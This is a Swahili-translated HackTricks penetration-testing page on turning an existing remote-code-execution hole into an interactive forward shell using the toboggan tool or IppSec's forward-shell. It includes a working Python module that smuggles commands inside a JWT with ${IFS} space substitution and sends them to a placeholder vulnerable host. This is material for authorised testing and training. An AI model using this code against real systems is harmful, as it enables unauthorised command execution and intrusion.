# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Kusambaza Shell kupitia Kituo cha RCE Kilichopo

{{#include ../banners/hacktricks-training.md}}


RCE inapopatikana lakini shell ya kurudi nyuma inazuiwa na ngome, NAT au uchujaji wa trafiki inayotoka, shell ya mbele kupitia kituo cha RCE inaweza kutoa kipindi chenye mwingiliano wa kiasi.<sup>[[1]](#references)</sup>

Zana inayopendekezwa kwa kusudi hili ni [toboggan](https://github.com/n3rada/toboggan.git), ambayo hufunika msingi wa utekelezaji wa amri kwa kipindi shirikishi.<sup>[[1]](#references)</sup>

Ili kutumia toboggan, unda moduli ya Python inayolingana na muktadha wa RCE wa mfumo lengwa; kiolesura cha moduli yake kinahitaji chaguo za kukokotoa za `execute(command, timeout)` zinazorudisha matokeo ya amri.<sup>[[1]](#references)</sup> Kwa mfano, moduli inayoitwa `nix.py` inaweza kupangwa hivi:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Endesha moduli kwa kutumia muundo wa sasa wa mstari wa amri wa toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Hii huanzisha kipindi shirikishi. Kwa mfumo wa nyuma wa Burp Suite uliojengewa ndani, tumia `toboggan --request burp_request.xml`; kwa mfumo wa nyuma unaofunika amri, tumia `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Uwezekano mwingine ni utekelezaji wa shell ya mbele wa `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Unahitaji kurekebisha sehemu zifuatazo:<sup>[[2]](#references)</sup>

- URL ya seva pangishi iliyo hatarini
- Kiambishi awali na kiambishi tamati cha payload yako (ikiwa vipo)
- Jinsi payload inavyotumwa (vichwa? data? maelezo ya ziada?)

Kisha, unaweza **kutuma amri** au kutumia **amri ya `upgrade`** ili kupata PTY kamili; utekelezaji huu hukagua matokeo kwa vipindi vya takribani sekunde 1.3.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [kuteleza kwenye theluji](https://github.com/n3rada/toboggan)
- [2] [ganda la mbele](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
